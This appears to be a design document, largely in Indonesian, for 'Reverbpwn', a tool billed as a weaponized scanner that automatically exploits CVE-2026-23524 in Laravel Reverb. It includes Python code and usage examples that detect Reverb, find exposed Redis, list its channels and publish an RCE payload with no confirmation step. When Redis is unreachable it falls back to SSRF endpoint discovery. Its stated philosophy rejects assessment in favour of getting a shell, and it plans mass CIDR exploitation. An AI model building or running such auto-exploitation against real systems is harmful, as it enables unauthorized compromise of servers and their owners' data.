# Scanner Architecture - CVE-2026-23524

## Filosofi: "Shoot First, Ask Questions Later"

Scanner ini dirancang dengan perspektif pentester nyata - **brutal, cepat, dan langsung ke tujuan**.

###  Yang TIDAK Dilakukan

1. **Version Checking** - Buang waktu mencocokkan versi yang jarang terdeteksi
2. **Passive Scanning** - Scanner biasa yang hanya report vulnerable atau tidak
3. **JSON Reports** - Output yang tidak actionable untuk pentester
4. **Thread-Safe Overkill** - Kompleksitas yang tidak perlu untuk tool exploit

###  Yang Dilakukan

1. **Auto-Exploitation** - Jika Reverb terdeteksi, LANGSUNG coba exploit
2. **Redis Discovery** - Otomatis scan port 6379 dan test koneksi
3. **Immediate Payload Delivery** - Kirim payload ke semua channel Reverb yang ditemukan
4. **Actionable Output** - EXPLOITED atau FAILED (bukan verbose JSON)
5. **SSRF Fallback** - Jika Redis tidak accessible, cari SSRF endpoints

---

## Arsitektur 3-Phase Exploitation Chain

```

    Phase 1: Presence Detection      
   WebSocket Upgrade Request       
   Cek header: Ratchet/Pusher      
   Cek response body: reverb       

                    
                    

    Phase 2: Redis Discovery          
   Parallel scan ports 6379-6381   
   Test PING command                
   Extract Redis version            
   Enumerate PubSub channels        

                    
                    

    Phase 3: EXPLOIT                  
   Jika Redis terbuka:              
       PUBLISH payload ke channels  
        RCE LANGSUNG              
   Jika Redis tertutup:             
       Scan common SSRF endpoints   
        Report untuk manual SSRF  

```

---

## Kode Kunci

### 1. WebSocket Detection

```python
def check_websocket_reverb(self, host, port=8080, timeout=3):
    headers = {
        "Upgrade": "websocket",
        "Sec-WebSocket-Protocol": "pusher-protocol-7"
    }
    response = requests.get(f"http://{host}:{port}/app/reverb", headers=headers)
    
    # Indikator Reverb/Ratchet
    return "ratchet" in response.headers.get("Server", "").lower()
```

**Key Points:**
- Pusher protocol handshake untuk deteksi Reverb
- Check `Server` header untuk "Ratchet" (library WebSocket Laravel)
- Fallback ke body check jika header kosong

### 2. Redis Auto-Discovery

```python
def discover_redis(self, host, ports=[6379, 6380, 6381]):
    for port in ports:
        r = redis.Redis(host=host, port=port, socket_connect_timeout=2)
        r.ping()  # Test konektivitas
        info = r.info()  # Get Redis version
        accessible.append({"client": r, "port": port, "version": info['redis_version']})
```

**Key Points:**
- Parallel scan multiple ports (default, replicas, sentinel)
- Extract version untuk intelligence gathering
- Return connected client untuk immediate exploitation

### 3. Channel Enumeration

```python
def find_reverb_channels(self, redis_client):
    channels = redis_client.pubsub_channels()
    
    # Filter Reverb patterns
    reverb_patterns = ['reverb:', 'laravel_', 'presence-', 'private-']
    reverb_channels = [ch for ch in channels if any(p in ch for p in reverb_patterns)]
    
    # Fallback ke default jika tidak ada active channels
    return reverb_channels or ['reverb:server:main']
```

**Key Points:**
- Pattern matching untuk Reverb-specific channels
- Fallback ke common defaults jika PubSub kosong
- Return multiple targets untuk maximum coverage

### 4. Immediate Exploitation

```python
def attempt_exploitation(self, host, redis_instances, payload):
    for redis_inst in redis_instances:
        channels = self.find_reverb_channels(redis_inst['client'])
        
        for channel in channels:
            subscribers = redis_inst['client'].publish(channel, payload)
            
            if subscribers > 0:
                self.log(f"EXPLOITATION SUCCESSFUL: {host}", "critical")
                return True
```

**Key Points:**
- **NO CONFIRMATION** - Langsung publish payload
- Test semua channels yang ditemukan
- Report subscriber count untuk validasi

### 5. SSRF Fallback

```python
def find_ssrf_endpoints(self, host, port=80):
    ssrf_candidates = [
        '/api/webhook', '/api/import', '/api/fetch',
        '/admin/url-preview', '/tools/curl'
    ]
    
    for endpoint in ssrf_candidates:
        response = requests.get(f"http://{host}:{port}{endpoint}")
        if response.status_code != 404:
            found.append(endpoint)
```

**Key Points:**
- Scan common Laravel SSRF-prone endpoints
- Report untuk manual Gopher URL exploitation
- Preparation untuk Phase 2 attack (SSRF module)

---

## Output Philosophy

###  Scanner Biasa (Useless)
```json
{
  "target": "192.168.1.100",
  "vulnerable": true,
  "version": "unknown",
  "recommendations": ["update to 1.7.0"]
}
```

###  Exploit Scanner (Actionable)
```
[] Payload delivered to reverb:server:main (3 subscribers)
[!!!] EXPLOITATION SUCCESSFUL: 192.168.1.100:6379
[!!!] Check for reverse shell connection!

EXPLOITED TARGETS:
       192.168.1.100:6379
```

**Pentester langsung tahu:**
- Exploit berhasil atau tidak
- Channel mana yang digunakan
- Berapa subscriber yang terima payload
- Target mana yang compromised

---

## Benchmark: Before vs After

| Feature | Scanner Lama | Scanner Baru |
|---------|-------------|--------------|
| **Deteksi Reverb** |  Port check saja |  WebSocket handshake |
| **Redis Discovery** |  Tidak ada |  Auto-scan 6379-6381 |
| **Version Check** |  Useless versi matching |  Tidak perlu - assume vuln |
| **Payload Delivery** |  Tidak ada |  Langsung PUBLISH |
| **SSRF Support** |  Tidak ada |  Endpoint finder |
| **Output** |  JSON report |  SHELL atau FAIL |
| **Actionable** |  Manual exploitation |  Auto-pwn |

---

## Usage Examples

### 1. Single Target Scan + Auto-Exploit

```bash
python3 Reverbpwn.py -S -t 192.168.1.100 -v
```

**Output:**
```
[] Attacking target: 192.168.1.100
[] Reverb/Ratchet detected on 192.168.1.100:8080
[] Scanning Redis ports on 192.168.1.100...
[!!!] Redis OPEN on 192.168.1.100:6379 (v7.0.12)
[] Initiating exploitation on 192.168.1.100
[] Found 5 Reverb channels
[] Payload delivered to reverb:server:main (3 subscribers)
[!!!] EXPLOITATION SUCCESSFUL: 192.168.1.100:6379
[!!!] Check for reverse shell connection!
```

### 2. Target Tanpa Redis (SSRF Fallback)

```bash
python3 Reverbpwn.py -S -t 10.10.10.50 -v
```

**Output:**
```
[] Attacking target: 10.10.10.50
[] Reverb detected via response body on 10.10.10.50:8080
[] Scanning Redis ports on 10.10.10.50...
[!] Redis not accessible - searching for SSRF vectors
[!] Potential SSRF endpoint: /api/webhook
[!] Potential SSRF endpoint: /admin/url-preview

SSRF vectors found - manual exploitation required
Use: python3 Reverbpwn.py --ssrf-url http://10.10.10.50/api/webhook
```

### 3. Debug Mode untuk Analysis

```bash
python3 Reverbpwn.py -S -t target.com -v -d
```

Menampilkan:
- WebSocket handshake details
- Redis connection attempts
- Channel enumeration verbosity
- Payload encoding details

---

## Integration dengan Exploit Modules

Scanner ini menginisiasi exploitation, kemudian hand off ke specialized modules:

```python
# Flow: Scanner -> Exploit Module
if redis_instances:
    # Scanner sudah temukan Redis open
    # Kirim ke RedisDirectExploit dengan connected client
    exploit.run_with_established_connection(redis_instances[0]['client'])

elif ssrf_endpoints:
    # Scanner temukan SSRF vector
    # Kirim ke RedisSsrfExploit
    ssrf_exploit.run(ssrf_endpoints[0], target_redis_host)
```

---

## Next Development

1. **Multi-target Scanning**
   - CIDR range support
   - Thread pool untuk parallel exploitation
   - Progress bar dengan live stats

2. **PHPGGC Integration**
   - Generate RCE payload on-the-fly
   - Laravel version auto-detection
   - Chain selection logic

3. **Shell Verification**
   - Listener integration
   - Auto-verify reverse shell connection
   - Fallback jika shell tidak connect

4. **Smart SSRF**
   - Auto-generate Gopher URLs
   - Parameter fuzzing untuk SSRF endpoints
   - Blind RCE verification via DNS/HTTP callbacks

---

## Pesan untuk Developer

> **Tools pentesting yang baik itu brutal, langsung ke tujuan, dan menghasilkan SHELL, bukan JSON report.**

Scanner ini bukan untuk compliance checking atau vulnerability assessment. Ini adalah **weaponized scanner** untuk penetration testing yang sebenarnya.

**Philosophy:**
- **Speed over Safety** - Pentester butuh speed, bukan thread-safe code
- **Action over Analysis** - Langsung exploit, bukan report
- **Shell over Stats** - Output yang penting adalah SHELL, bukan statistik
